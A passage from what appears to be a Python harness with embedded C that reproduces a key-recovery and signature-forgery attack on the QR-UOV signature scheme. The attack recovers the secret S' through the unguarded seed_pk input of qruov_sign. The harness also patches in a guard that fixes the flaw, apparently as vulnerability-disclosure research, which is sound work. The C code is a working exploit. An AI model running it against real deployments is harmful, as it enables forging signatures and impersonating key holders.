static void build_system_from_sdt(uint8_t eqn_out[QRUOV_m * QRUOV_m],
                                  uint8_t u_out[QRUOV_m],
                                  const uint8_t sdt[QRUOV_M * QRUOV_V * QRUOV_L],
                                  const uint8_t y[QRUOV_V * QRUOV_L],
                                  const SEED_PK seed_pk)
{
    const int perm0 = QRUOV_perm(0);
    prg pk_prg;
    uint8_t pi1_y[QRUOV_V * QRUOV_L];
    uint8_t y_pi1_y[QRUOV_L];
    uint8_t y_pi1_sd[QRUOV_M * QRUOV_L];
    uint8_t y_pi2[QRUOV_M * QRUOV_L];
    uint8_t y_fi2[QRUOV_M * QRUOV_L];
    prg_init(&pk_prg, seed_pk);
    for (int eq = 0; eq < QRUOV_m; eq++) {
        uint8_t pi1[QRUOV_V * QRUOV_V * QRUOV_L];
        uint8_t pi2t[QRUOV_M * QRUOV_V * QRUOV_L];
        prepare_pi1_from_prg(pi1, &pk_prg, (uint16_t)eq);
        prepare_pi2t_from_prg(pi2t, &pk_prg, (uint16_t)eq);
        fql_mul_VxV_V(pi1_y, pi1, y);
        fql_dot_V(y_pi1_y, y, pi1_y);
        fql_mul_MxV_V(y_pi1_sd, sdt, pi1_y);
        fql_mul_MxV_V(y_pi2, pi2t, y);
        fql_sub_M(y_fi2, y_pi2, y_pi1_sd);
        fql_add_M(y_fi2, y_fi2, y_fi2);
        fql_perm_M(&eqn_out[eq * QRUOV_m], y_fi2);
        u_out[eq] = y_pi1_y[perm0];
    }
    prg_free(&pk_prg);
}

static int forge_from_sd(uint8_t *sm_out, unsigned long long *smlen_out,
                         const SEED_PK real_seed_pk,
                         const uint8_t sd_in[QRUOV_n2],
                         const uint8_t *msg, size_t msg_len)
{
    uint8_t sd[QRUOV_tau_n2];
    memset(sd, 0, sizeof(sd));
    memcpy(sd, sd_in, QRUOV_n2);
    uint8_t sdt[QRUOV_M * QRUOV_V * QRUOV_L];
    uint8_t y[QRUOV_V * QRUOV_L];
    uint8_t eqn[QRUOV_m * QRUOV_m];
    uint8_t u[QRUOV_m];
    uint8_t oil[QRUOV_m];
    SEED_SK sy, sr, ssol;
    SALT sig_r;
    SIG_S sig_s;

    derive_bytes(sy,   SEED_SK_LEN, "QRUOV10-FORGE-Y",   0, 0);
    derive_bytes(sr,   SEED_SK_LEN, "QRUOV10-FORGE-R",   0, 0);
    derive_bytes(ssol, SEED_SK_LEN, "QRUOV10-FORGE-SOL", 0, 0);

    prepare_sdt_from_sd(sdt, sd);
    prepare_y_from_seed(y, sy);
    build_system_from_sdt(eqn, u, sdt, y, real_seed_pk);
    if (qruov_common_sign_solve_oil(oil, sig_r, eqn, u, real_seed_pk,
                                    sr, ssol, msg, msg_len) != 0) {
        return -1;
    }
    qruov_common_sig_s(sig_s, sd, y, oil);
    memcpy(sm_out, sig_r, SALT_LEN);
    store_fq(sm_out + SALT_LEN, sig_s, SIG_S_COEFF_LEN);
    memcpy(sm_out + QRUOV_SIG_LEN, msg, msg_len);
    *smlen_out = QRUOV_SIG_LEN + msg_len;
    return 0;
}

static int cmp_16(const void *a, const void *b) { return memcmp(a, b, 16); }
static int cmp_32(const void *a, const void *b) { return memcmp(a, b, 32); }

static size_t count_duplicates(const uint8_t *buf, size_t count, size_t width)
{
    uint8_t *copy = (uint8_t *)malloc(count * width);
    if (!copy) abort();
    memcpy(copy, buf, count * width);
    qsort(copy, count, width, width == 16 ? cmp_16 : cmp_32);
    size_t dups = 0;
    for (size_t i = 1; i < count; i++) {
        if (memcmp(copy + (i - 1) * width, copy + i * width, width) == 0) dups++;
    }
    free(copy);
    return dups;
}

int main(int argc, char **argv)
{
    int nthreads = (argc > 1) ? atoi(argv[1]) : 8;
    if (nthreads < 1) nthreads = 1;
    if (nthreads > 16) nthreads = 16;

    double t_all0 = now_sec();

    /* 0. Victim generates keypair via unmodified NIST crypto_sign_keypair */
    unsigned char ent[48];
    for (int i = 0; i < 48; i++) ent[i] = (unsigned char)(0x3Cu + i * 5);
    randombytes_init(ent, NULL, 256);

    uint8_t real_pk[CRYPTO_PUBLICKEYBYTES];
    victim_oracle_t oracle;
    if (crypto_sign_keypair(real_pk, oracle.victim_sk) != 0) return 2;
    qruov_init();

    /* Honest NIST crypto_sign + crypto_sign_open sanity check */
    const uint8_t hon_msg[] = "QR-UOV-10 honest NIST API control message";
    uint8_t hon_sm[CRYPTO_BYTES + 128], hon_out[CRYPTO_BYTES + 128];
    unsigned long long hon_smlen = 0, hon_mlen = 0;
    int rc_hon_sign = crypto_sign(hon_sm, &hon_smlen, hon_msg, sizeof(hon_msg) - 1, oracle.victim_sk);
    int rc_hon_open = crypto_sign_open(hon_out, &hon_mlen, hon_sm, hon_smlen, real_pk);
    int honest_api_ok = (rc_hon_sign == 0 && rc_hon_open == 0 &&
                         hon_mlen == sizeof(hon_msg) - 1 &&
                         memcmp(hon_out, hon_msg, sizeof(hon_msg) - 1) == 0);

    /* Unpack real pk_p3 using the exact chunked layout from qruov_verify */
    SEED_PK all_seed_pks[K_TOTAL];
    memcpy(all_seed_pks[0], real_pk, SEED_PK_LEN);

    uint8_t real_p3[QRUOV_m * D_P3];
    size_t p3_offset = 0;
    for (int eq_base = 0; eq_base < QRUOV_m; eq_base += P3_CHUNK_EQS) {
        int chunk_eqs = QRUOV_m - eq_base;
        if (chunk_eqs > P3_CHUNK_EQS) chunk_eqs = P3_CHUNK_EQS;
        size_t chunk_coeffs = (size_t)chunk_eqs * D_P3;
        if (!load_fq_checked(&real_p3[(size_t)eq_base * D_P3],
                             real_pk + SEED_PK_LEN + p3_offset, chunk_coeffs)) {
            return 3;
        }
        p3_offset += BITS2BYTE(QRUOV_q_LOG * chunk_coeffs);
    }

    /* 1. Stage 1: Collect 26 x 540 fresh-randomness signatures via unmodified
     *    qruov_sign and linearly recover all 26 alternate pk_p3's. */
    double t1_0 = now_sec();
    stage1_ctx_t s1;
    memset(&s1, 0, sizeof(s1));
    s1.oracle = &oracle;
    s1.p3_rec = (uint8_t *)malloc((size_t)K_WRONG * QRUOV_m * D_P3);
    s1.all_salts    = (uint8_t *)malloc((size_t)K_WRONG * Q_SIGS * SALT_LEN);
    s1.all_seed_y   = (uint8_t *)malloc((size_t)K_WRONG * Q_SIGS * SEED_SK_LEN);
    s1.all_seed_r   = (uint8_t *)malloc((size_t)K_WRONG * Q_SIGS * SEED_SK_LEN);
    s1.all_seed_sol = (uint8_t *)malloc((size_t)K_WRONG * Q_SIGS * SEED_SK_LEN);
    if (!s1.p3_rec || !s1.all_salts || !s1.all_seed_y || !s1.all_seed_r || !s1.all_seed_sol) abort();
    pthread_mutex_init(&s1.mu, NULL);

    for (int w = 0; w < K_WRONG; w++) {
        derive_bytes(s1.wrong_pks[w], SEED_PK_LEN, "QRUOV10-WRONG-PK", (uint32_t)(w + 1), 0);
        if (memcmp(s1.wrong_pks[w], all_seed_pks[0], SEED_PK_LEN) == 0) {
            s1.wrong_pks[w][0] ^= 0xFF;
        }
        memcpy(all_seed_pks[w + 1], s1.wrong_pks[w], SEED_PK_LEN);
    }

    pthread_t threads[16];
    int s1_threads = nthreads < K_WRONG ? nthreads : K_WRONG;
    for (int t = 0; t < s1_threads; t++) {
        if (pthread_create(&threads[t], NULL, stage1_worker, &s1) != 0) abort();
    }
    for (int t = 0; t < s1_threads; t++) pthread_join(threads[t], NULL);
    pthread_mutex_destroy(&s1.mu);
    double t1_1 = now_sec();

    int p3_full_rank_count = 0;
    int p3_total_resid_errs = 0;
    int total_sign_retries = 0;
    for (int w = 0; w < K_WRONG; w++) {
        if (s1.status[w] == 0 && s1.ranks[w] == D_P3) p3_full_rank_count++;
        p3_total_resid_errs += s1.resid_errs[w];
        total_sign_retries += s1.sign_failures[w];
    }

    size_t total_calls = (size_t)K_WRONG * Q_SIGS;
    size_t dup_salts    = count_duplicates(s1.all_salts,    total_calls, SALT_LEN);
    size_t dup_seed_y   = count_duplicates(s1.all_seed_y,   total_calls, SEED_SK_LEN);
    size_t dup_seed_r   = count_duplicates(s1.all_seed_r,   total_calls, SEED_SK_LEN);
    size_t dup_seed_sol = count_duplicates(s1.all_seed_sol, total_calls, SEED_SK_LEN);

    /* Post-hoc verification (evaluation only, not used by attacker): check that
     * all 26 recovered P3's match qruov_keygen(wrong_pk, victim_sk) 100%. */
    size_t p3_eval_matches = 0;
    size_t p3_eval_total = (size_t)K_WRONG * QRUOV_m * D_P3;
    for (int w = 0; w < K_WRONG; w++) {
        uint8_t true_p3_ser[P3_SERIALIZED_LEN];
        uint8_t true_p3[QRUOV_m * D_P3];
        qruov_keygen(s1.wrong_pks[w], oracle.victim_sk, true_p3_ser);
        size_t off = 0;
        for (int eq_base = 0; eq_base < QRUOV_m; eq_base += P3_CHUNK_EQS) {
            int ce = QRUOV_m - eq_base;
            if (ce > P3_CHUNK_EQS) ce = P3_CHUNK_EQS;
            size_t cc = (size_t)ce * D_P3;
            load_fq(&true_p3[(size_t)eq_base * D_P3], true_p3_ser + off, cc);
            off += BITS2BYTE(QRUOV_q_LOG * cc);
        }
        const uint8_t *rec = &s1.p3_rec[(size_t)w * QRUOV_m * D_P3];
        for (size_t i = 0; i < (size_t)QRUOV_m * D_P3; i++) {
            if (rec[i] == true_p3[i]) p3_eval_matches++;
        }
    }

    /* 2. Stage 2: Build public M_quad^T (1378 x 1458 over F_127^3) plus public
     *    P2' arrays (1458 x M x V) and diagonal P3 arrays (1458 x M), then find
     *    left-kernel basis N (80 x 1458) via parallel Gaussian elimination. */
    double t2_0 = now_sec();
    uint8_t *M0 = (uint8_t *)malloc((size_t)D_QUAD * R_EQS);
    uint8_t *M1 = (uint8_t *)malloc((size_t)D_QUAD * R_EQS);
    uint8_t *M2 = (uint8_t *)malloc((size_t)D_QUAD * R_EQS);
    /* Save copy of M_quad^T to verify N * M_quad == 0 afterwards */
    uint8_t *M0_orig = (uint8_t *)malloc((size_t)D_QUAD * R_EQS);
    uint8_t *M1_orig = (uint8_t *)malloc((size_t)D_QUAD * R_EQS);
    uint8_t *M2_orig = (uint8_t *)malloc((size_t)D_QUAD * R_EQS);
    /* L_all[a][r][v][3]: public P2'_{r, v, a} */
    uint8_t *L_all = (uint8_t *)malloc((size_t)QRUOV_M * R_EQS * QRUOV_V * 3);
    /* y_all[a][r][3]: diagonal P3_{r, a, a} */
    uint8_t *y_all = (uint8_t *)malloc((size_t)QRUOV_M * R_EQS * 3);
    if (!M0 || !M1 || !M2 || !M0_orig || !M1_orig || !M2_orig || !L_all || !y_all) abort();

    for (int k = 0; k < K_TOTAL; k++) {
        prg pk_prg;
        prg_init(&pk_prg, all_seed_pks[k]);
        for (int eq = 0; eq < QRUOV_m; eq++) {
            int r = k * QRUOV_m + eq;
            uint8_t pi1_c[QRUOV_tau_n1];
            uint8_t pi2_c[QRUOV_tau_n2];
            prepare_pi1_coeffs_from_prg(pi1_c, &pk_prg, (uint16_t)eq);
            prepare_pi2_coeffs_from_prg(pi2_c, &pk_prg, (uint16_t)eq);

            for (int c = 0; c < D_QUAD; c++) {
                size_t idx = (size_t)c * R_EQS + (size_t)r;
                M0[idx] = pi1_c[c * 3 + 0];
                M1[idx] = pi1_c[c * 3 + 1];
                M2[idx] = pi1_c[c * 3 + 2];
            }
            for (int v = 0; v < QRUOV_V; v++) {
                for (int a = 0; a < QRUOV_M; a++) {
                    uint8_t *dst = &L_all[(((size_t)a * R_EQS + (size_t)r) * QRUOV_V + (size_t)v) * 3];
                    const uint8_t *src = &pi2_c[(v * QRUOV_M + a) * 3];
                    dst[0] = src[0]; dst[1] = src[1]; dst[2] = src[2];
                }
            }
            const uint8_t *p3_eq = (k == 0)
                ? &real_p3[(size_t)eq * D_P3]
                : &s1.p3_rec[((size_t)(k - 1) * QRUOV_m + (size_t)eq) * D_P3];
            for (int a = 0; a < QRUOV_M; a++) {
                int diag_blk = a * QRUOV_M - (a * (a - 1)) / 2;
                uint8_t *dst = &y_all[((size_t)a * R_EQS + (size_t)r) * 3];
                dst[0] = p3_eq[diag_blk * 3 + 0];
                dst[1] = p3_eq[diag_blk * 3 + 1];
                dst[2] = p3_eq[diag_blk * 3 + 2];
            }
        }
        prg_free(&pk_prg);
    }

    memcpy(M0_orig, M0, (size_t)D_QUAD * R_EQS);
    memcpy(M1_orig, M1, (size_t)D_QUAD * R_EQS);
    memcpy(M2_orig, M2, (size_t)D_QUAD * R_EQS);

    elim_ctx_t ec;
    ec.M0 = M0; ec.M1 = M1; ec.M2 = M2;
    ec.nthreads = nthreads;
    ec.stop = 0;
    pthread_barrier_init(&ec.bar_start, NULL, (unsigned)(nthreads + 1));
    pthread_barrier_init(&ec.bar_done, NULL, (unsigned)(nthreads + 1));
    elim_arg_t eargs[16];
    for (int t = 0; t < nthreads; t++) {
        eargs[t].ctx = &ec;
        eargs[t].tid = t;
        if (pthread_create(&threads[t], NULL, elim_worker, &eargs[t]) != 0) abort();
    }

    int piv_cols[D_QUAD];
    uint8_t is_piv[R_EQS];
    memset(is_piv, 0, sizeof(is_piv));
    int row = 0;
    int inv_ok = 1;

    for (int col = 0; col < R_EQS && row < D_QUAD; col++) {
        int piv = -1;
        for (int i = row; i < D_QUAD; i++) {
            size_t idx = (size_t)i * R_EQS + (size_t)col;
            if (!fql3_is_zero(M0[idx], M1[idx], M2[idx])) {
                piv = i;
                break;
            }
        }
        if (piv < 0) continue;

        is_piv[col] = 1;
        piv_cols[row] = col;
        if (piv != row) {
            uint8_t *ra0 = &M0[(size_t)row * R_EQS], *rb0 = &M0[(size_t)piv * R_EQS];
            uint8_t *ra1 = &M1[(size_t)row * R_EQS], *rb1 = &M1[(size_t)piv * R_EQS];
            uint8_t *ra2 = &M2[(size_t)row * R_EQS], *rb2 = &M2[(size_t)piv * R_EQS];
            for (int j = col; j < R_EQS; j++) {
                uint8_t t0 = ra0[j]; ra0[j] = rb0[j]; rb0[j] = t0;
                uint8_t t1 = ra1[j]; ra1[j] = rb1[j]; rb1[j] = t1;
                uint8_t t2 = ra2[j]; ra2[j] = rb2[j]; rb2[j] = t2;
            }
        }

        uint8_t pval[3] = {
            M0[(size_t)row * R_EQS + (size_t)col],
            M1[(size_t)row * R_EQS + (size_t)col],
            M2[(size_t)row * R_EQS + (size_t)col],
        };
        uint8_t pinv[3], chk[3];
        fql3_inv(pinv, pval);
        fql3_mul(chk, pval, pinv);
        if (chk[0] != 1 || chk[1] != 0 || chk[2] != 0) inv_ok = 0;

        uint8_t *pr0 = &M0[(size_t)row * R_EQS];
        uint8_t *pr1 = &M1[(size_t)row * R_EQS];
        uint8_t *pr2 = &M2[(size_t)row * R_EQS];
        for (int j = col; j < R_EQS; j++) {
            uint8_t x[3] = {pr0[j], pr1[j], pr2[j]};
            uint8_t z[3];
            fql3_mul(z, x, pinv);
            pr0[j] = z[0]; pr1[j] = z[1]; pr2[j] = z[2];
        }

        if (row + 1 < D_QUAD) {
            ec.cur_row = row;
            ec.cur_col = col;
            pthread_barrier_wait(&ec.bar_start);
            pthread_barrier_wait(&ec.bar_done);
        }
        row++;
    }

    ec.stop = 1;
    pthread_barrier_wait(&ec.bar_start);
    for (int t = 0; t < nthreads; t++) pthread_join(threads[t], NULL);
    pthread_barrier_destroy(&ec.bar_start);
    pthread_barrier_destroy(&ec.bar_done);

    int mquad_rank = row;
    int free_cols[R_EQS];
    int n_free = 0;
    for (int col = 0; col < R_EQS; col++) {
        if (!is_piv[col]) free_cols[n_free++] = col;
    }

    /* Back-substitute ONLY on the n_free (= 80) free columns -> E[D_QUAD][D_KER][3] */
    uint8_t (*E)[D_KER][3] = (uint8_t (*)[D_KER][3])calloc((size_t)D_QUAD, sizeof(*E));
    if (!E) abort();
    if (mquad_rank == D_QUAD && n_free == D_KER) {
        for (int i = 0; i < D_QUAD; i++) {
            for (int j = 0; j < D_KER; j++) {
                size_t idx = (size_t)i * R_EQS + (size_t)free_cols[j];
                E[i][j][0] = M0[idx];
                E[i][j][1] = M1[idx];
                E[i][j][2] = M2[idx];
            }
        }
        for (int i = D_QUAD - 1; i >= 0; i--) {
            for (int t = i + 1; t < D_QUAD; t++) {
                int pc = piv_cols[t];
                size_t idx = (size_t)i * R_EQS + (size_t)pc;
                uint8_t u0 = M0[idx], u1 = M1[idx], u2 = M2[idx];
                if ((u0 | u1 | u2) == 0) continue;
                uint32_t nu0 = u0 ? (127u - u0) : 0u;
                uint32_t nu1 = u1 ? (127u - u1) : 0u;
                uint32_t nu2 = u2 ? (127u - u2) : 0u;
                uint32_t m00 = nu0, m01 = nu2, m02 = nu1;
                uint32_t m10 = nu1;
                uint32_t m11 = (nu0 + nu2) >= 127u ? (nu0 + nu2 - 127u) : (nu0 + nu2);
                uint32_t m12 = (nu1 + nu2) >= 127u ? (nu1 + nu2 - 127u) : (nu1 + nu2);
                uint32_t m20 = nu2, m21 = nu1, m22 = m11;
                for (int j = 0; j < D_KER; j++) {
                    uint32_t b0 = E[t][j][0], b1 = E[t][j][1], b2 = E[t][j][2];
                    E[i][j][0] = mod127_u32(E[i][j][0] + m00 * b0 + m01 * b1 + m02 * b2);
                    E[i][j][1] = mod127_u32(E[i][j][1] + m10 * b0 + m11 * b1 + m12 * b2);
                    E[i][j][2] = mod127_u32(E[i][j][2] + m20 * b0 + m21 * b1 + m22 * b2);
                }
            }
        }
    }

    /* Verify N * M_quad == 0 identically across all 80 x 1378 entries! */
    int kernel_check_errs = 0;
    if (mquad_rank == D_QUAD && n_free == D_KER) {
        for (int c = 0; c < D_QUAD; c++) {
            const uint8_t *r0 = &M0_orig[(size_t)c * R_EQS];
            const uint8_t *r1 = &M1_orig[(size_t)c * R_EQS];
            const uint8_t *r2 = &M2_orig[(size_t)c * R_EQS];
            for (int j = 0; j < D_KER; j++) {
                uint32_t acc0 = r0[free_cols[j]];
                uint32_t acc1 = r1[free_cols[j]];
                uint32_t acc2 = r2[free_cols[j]];
                /* Subtract sum_i M_orig[c, piv_cols[i]] * E[i, j] */
                uint32_t s0 = 0, s1 = 0, s2 = 0;
                for (int i = 0; i < D_QUAD; i++) {
                    int pc = piv_cols[i];
                    uint32_t a0 = r0[pc], a1 = r1[pc], a2 = r2[pc];
                    uint32_t b0 = E[i][j][0], b1 = E[i][j][1], b2 = E[i][j][2];
                    s0 += a0 * b0 + a1 * b2 + a2 * b1;
                    s1 += a0 * b1 + a1 * b0 + a1 * b2 + a2 * b1 + a2 * b2;
                    s2 += a0 * b2 + a1 * b1 + a2 * b0 + a2 * b2;
                }
                if (mod127_u32(acc0 + 127u - (s0 % 127u)) != 0 ||
                    mod127_u32(acc1 + 127u - (s1 % 127u)) != 0 ||
                    mod127_u32(acc2 + 127u - (s2 % 127u)) != 0) {
                    kernel_check_errs++;
                }
            }
        }
    } else {
        kernel_check_errs = -1;
    }
    double t2_1 = now_sec();

    /* 3. Stage 3: Solve M = 18 decoupled 80 x 52 linear systems over F_127^3
     *    to recover every column a of S'. */
    double t3_0 = now_sec();
    uint8_t sd_rec[QRUOV_n2];
    memset(sd_rec, 0, sizeof(sd_rec));
    int col_full_rank_count = 0;
    int col_resid_errs = 0;

    if (mquad_rank == D_QUAD && n_free == D_KER && kernel_check_errs == 0) {
        for (int a = 0; a < QRUOV_M; a++) {
            uint8_t Aa[D_KER][QRUOV_V][3];
            uint8_t ba[D_KER][3];
            uint8_t sa[QRUOV_V][3];

            for (int j = 0; j < D_KER; j++) {
                /* Compute (N * L_a)[j, v] for all v in 0..V-1 */
                for (int v = 0; v < QRUOV_V; v++) {
                    const uint8_t *lf = &L_all[(((size_t)a * R_EQS + (size_t)free_cols[j]) * QRUOV_V + (size_t)v) * 3];
                    uint32_t s0 = 0, s1 = 0, s2 = 0;
                    for (int i = 0; i < D_QUAD; i++) {
                        const uint8_t *lp = &L_all[(((size_t)a * R_EQS + (size_t)piv_cols[i]) * QRUOV_V + (size_t)v) * 3];
                        uint32_t e0 = E[i][j][0], e1 = E[i][j][1], e2 = E[i][j][2];
                        uint32_t l0 = lp[0], l1 = lp[1], l2 = lp[2];
                        s0 += e0 * l0 + e1 * l2 + e2 * l1;
                        s1 += e0 * l1 + e1 * l0 + e1 * l2 + e2 * l1 + e2 * l2;
                        s2 += e0 * l2 + e1 * l1 + e2 * l0 + e2 * l2;
                    }
                    Aa[j][v][0] = mod127_u32(lf[0] + 127u - (s0 % 127u));
                    Aa[j][v][1] = mod127_u32(lf[1] + 127u - (s1 % 127u));
                    Aa[j][v][2] = mod127_u32(lf[2] + 127u - (s2 % 127u));
                }
                /* Compute 2^-1 * (N * y_a)[j] */
                const uint8_t *yf = &y_all[((size_t)a * R_EQS + (size_t)free_cols[j]) * 3];
                uint32_t s0 = 0, s1 = 0, s2 = 0;
                for (int i = 0; i < D_QUAD; i++) {
                    const uint8_t *yp = &y_all[((size_t)a * R_EQS + (size_t)piv_cols[i]) * 3];
                    uint32_t e0 = E[i][j][0], e1 = E[i][j][1], e2 = E[i][j][2];
                    uint32_t y0 = yp[0], y1 = yp[1], y2 = yp[2];
                    s0 += e0 * y0 + e1 * y2 + e2 * y1;
                    s1 += e0 * y1 + e1 * y0 + e1 * y2 + e2 * y1 + e2 * y2;
                    s2 += e0 * y2 + e1 * y1 + e2 * y0 + e2 * y2;
                }
                uint8_t d0 = mod127_u32(yf[0] + 127u - (s0 % 127u));
                uint8_t d1 = mod127_u32(yf[1] + 127u - (s1 % 127u));
                uint8_t d2 = mod127_u32(yf[2] + 127u - (s2 % 127u));
                ba[j][0] = mod127_u32((uint32_t)INV2_Q * d0);
                ba[j][1] = mod127_u32((uint32_t)INV2_Q * d1);
                ba[j][2] = mod127_u32((uint32_t)INV2_Q * d2);
            }

            int r_col = 0, e_col = 0;
            if (solve_col_fql3(Aa, ba, sa, &r_col, &e_col) == 0 && r_col == QRUOV_V) {
                col_full_rank_count++;
                for (int v = 0; v < QRUOV_V; v++) {
                    memcpy(&sd_rec[(v * QRUOV_M + a) * QRUOV_L], sa[v], QRUOV_L);
                }
            }
            col_resid_errs += e_col;
        }
    }
    double t3_1 = now_sec();

    /* Evaluation check (NOT used by attacker): compare sd_rec vs true sd */
    uint8_t true_sd[QRUOV_tau_n2];
    prepare_sd_from_seed(true_sd, oracle.victim_sk);
    size_t sd_exact_matches = 0;
    for (size_t i = 0; i < QRUOV_n2; i++) {
        if (sd_rec[i] == true_sd[i]) sd_exact_matches++;
    }

    /* 4. Stage 4: Forge a fresh message using ONLY (real_pk[:16], sd_rec) and
     *    verify with UNMODIFIED crypto_sign_open(..., real_pk). */
    double t4_0 = now_sec();
    const uint8_t forge_msg[] =
        "QR-UOV-10 fresh message forged purely from recovered S' (zero seed_sk)";
    const size_t forge_mlen = sizeof(forge_msg) - 1;
    uint8_t forge_sm[CRYPTO_BYTES + 256];
    unsigned long long forge_smlen = 0;
    uint8_t open_msg[CRYPTO_BYTES + 256];
    unsigned long long open_mlen = 0;

    int rc_forge_sign = forge_from_sd(forge_sm, &forge_smlen, real_pk, sd_rec,
                                      forge_msg, forge_mlen);
    int rc_forge_open = -1;
    int forge_msg_matches = 0;
    if (rc_forge_sign == 0) {
        rc_forge_open = crypto_sign_open(open_msg, &open_mlen,
                                         forge_sm, forge_smlen, real_pk);
        forge_msg_matches = (rc_forge_open == 0 && open_mlen == forge_mlen &&
                             memcmp(open_msg, forge_msg, forge_mlen) == 0);
    }

    /* Negative forgery control: corrupt 1 coefficient of recovered S' */
    uint8_t bad_sd[QRUOV_n2];
    memcpy(bad_sd, sd_rec, QRUOV_n2);
    bad_sd[0] = (uint8_t)((bad_sd[0] + 1u) % QRUOV_q);
    uint8_t bad_sm[CRYPTO_BYTES + 256];
    unsigned long long bad_smlen = 0;
    uint8_t bad_out[CRYPTO_BYTES + 256];
    unsigned long long bad_mlen = 0;
    int rc_bad_sign = forge_from_sd(bad_sm, &bad_smlen, real_pk, bad_sd,
                                    forge_msg, forge_mlen);
    int rc_bad_open = (rc_bad_sign == 0)
        ? crypto_sign_open(bad_out, &bad_mlen, bad_sm, bad_smlen, real_pk)
        : -99;
    double t4_1 = now_sec();
    double t_all1 = now_sec();

    printf("{\n");
    printf("  \"threads\": %d,\n", nthreads);
    printf("  \"honest_api_ok\": %s,\n", honest_api_ok ? "true" : "false");
    printf("  \"wrong_seed_pks\": %d,\n", K_WRONG);
    printf("  \"sigs_per_wrong_seed_pk\": %d,\n", Q_SIGS);
    printf("  \"total_qruov_sign_calls\": %zu,\n", total_calls);
    printf("  \"rank_retries\": %d,\n", total_sign_retries);
    printf("  \"duplicate_seed_y\": %zu,\n", dup_seed_y);
    printf("  \"duplicate_seed_r\": %zu,\n", dup_seed_r);
    printf("  \"duplicate_seed_sol\": %zu,\n", dup_seed_sol);
    printf("  \"duplicate_salts\": %zu,\n", dup_salts);
    printf("  \"p3_full_rank_count\": %d,\n", p3_full_rank_count);
    printf("  \"p3_total_resid_errs\": %d,\n", p3_total_resid_errs);
    printf("  \"p3_eval_exact_matches\": %zu,\n", p3_eval_matches);
    printf("  \"p3_eval_total_coeffs\": %zu,\n", p3_eval_total);
    printf("  \"mquad_rows\": %d,\n", R_EQS);
    printf("  \"mquad_cols\": %d,\n", D_QUAD);
    printf("  \"mquad_rank\": %d,\n", mquad_rank);
    printf("  \"left_kernel_dim\": %d,\n", n_free);
    printf("  \"fql3_inv_ok\": %s,\n", inv_ok ? "true" : "false");
    printf("  \"kernel_check_errs\": %d,\n", kernel_check_errs);
    printf("  \"col_full_rank_count\": %d,\n", col_full_rank_count);
    printf("  \"col_total\": %d,\n", QRUOV_M);
    printf("  \"col_resid_errs\": %d,\n", col_resid_errs);
    printf("  \"sd_exact_matches\": %zu,\n", sd_exact_matches);
    printf("  \"sd_total_bytes\": %d,\n", QRUOV_n2);
    printf("  \"forge_sign_rc\": %d,\n", rc_forge_sign);
    printf("  \"forge_open_rc\": %d,\n", rc_forge_open);
    printf("  \"forge_msg_matches\": %s,\n", forge_msg_matches ? "true" : "false");
    printf("  \"corrupted_sd_open_rc\": %d,\n", rc_bad_open);
    printf("  \"stage1_sign_and_p3_sec\": %.4f,\n", t1_1 - t1_0);
    printf("  \"stage2_left_kernel_sec\": %.4f,\n", t2_1 - t2_0);
    printf("  \"stage3_solve_S_prime_sec\": %.4f,\n", t3_1 - t3_0);
    printf("  \"stage4_forge_verify_sec\": %.4f,\n", t4_1 - t4_0);
    printf("  \"total_c_sec\": %.4f\n", t_all1 - t_all0);
    printf("}\n");

    free(E);
    free(y_all);
    free(L_all);
    free(M2_orig);
    free(M1_orig);
    free(M0_orig);
    free(M2);
    free(M1);
    free(M0);
    free(s1.all_seed_sol);
    free(s1.all_seed_r);
    free(s1.all_seed_y);
    free(s1.all_salts);
    free(s1.p3_rec);
    return 0;
}
"""

REPAIR_GUARD = """\
    SEED_PK expected_seed_pk;
    prepare_seed_pk_from_seed(expected_seed_pk, seed_sk);
    uint8_t pk_diff = 0;
    for (size_t i = 0; i < SEED_PK_LEN; i++) {
        pk_diff |= (uint8_t)(seed_pk[i] ^ expected_seed_pk[i]);
    }
    secure_zero(expected_seed_pk, sizeof(expected_seed_pk));
    if (pk_diff != 0) {
        return -1;
    }
"""


def sha256(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def squash(text: str) -> str:
    text = unicodedata.normalize("NFKC", text).replace("−", "-")
    return re.sub(r"[\x00-\x20]+", "", text)


def parse_kv_line(line: str) -> dict[str, str]:
    out = {}
    for tok in line.strip().split():
        k, v = tok.split("=", 1)
        out[k] = v
    return out


def emit(result: dict, output: Path | None) -> int:
    encoded = json.dumps(result, indent=2, sort_keys=True) + "\n"
    if output:
        output.parent.mkdir(parents=True, exist_ok=True)
        output.write_text(encoded)
    print(encoded, end="")
    return {"PASS": 0, "SKIP": 77}.get(result["status"], 1)


def compute_param_table() -> dict[str, dict]:
    table = {}
    for name, cat, q, L, v, m, is_main in ALL_PARAMS:
        V = v // L
        M = m // L
        D = L * M * (M + 1) // 2
        Dq = V * (V + 1) // 2
        K = math.ceil((V * (V + 3) // 2) / m)
        d_ker = K * m - Dq
        wrong_pks = K - 1
        min_queries = wrong_pks * D
        # Coupled off-diagonal lower bound: d_ker * M*(M+1)/2 >= V*M
        d_need_cpl = math.ceil(2 * V / (M + 1))
        K_cpl = math.ceil((Dq + d_need_cpl) / m)
        table[name] = {
            "category": cat,
            "main_set": is_main,
            "q": q,
            "L": L,
            "v": v,
            "m": m,
            "V": V,
            "M": M,
            "p3_eq_coeffs_D": D,
            "quad_monomials_Dq": Dq,
            "K_total_seed_pks": K,
            "wrong_seed_pks": wrong_pks,
            "left_kernel_dim": d_ker,
            "min_wrong_seed_pk_queries": min_queries,
            "min_queries_log2": round(math.log2(min_queries), 2),
            "coupled_K_total": K_cpl,
            "coupled_min_queries": (K_cpl - 1) * D,
        }
    return table


def patch_qruov_c_with_guard(src_path: Path, dst_path: Path) -> None:
    src = src_path.read_text(encoding="ascii")
    sig = (
        "int qruov_sign(const SEED_PK seed_pk, const SEED_SK seed_sk, "
        "const SEED_SK seed_y, const SEED_SK seed_r, const SEED_SK seed_sol, "
        "const uint8_t msg[], size_t msg_len, SALT sig_r, SIG_S sig_s)\n{\n"
    )
    if sig not in src:
        raise RuntimeError(f"Expected qruov_sign signature not found in {src_path}")
    patched = src.replace(sig, sig + REPAIR_GUARD, 1)
    dst_path.write_text(patched, encoding="ascii")


def main() -> int:
    t0 = time.monotonic()
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--output", type=Path)
    args = parser.parse_args()

    pinned = {"QR-UOV/QR-UOV-spec.pdf": SPEC_SHA256}
    for tree in TREES:
        for fname, digest in COMMON_PINS.items():
            pinned[f"QR-UOV/{PACKAGE}/{tree}/{fname}"] = digest
    for rel, digest in TREE_QRUOV_C_PINS.items():
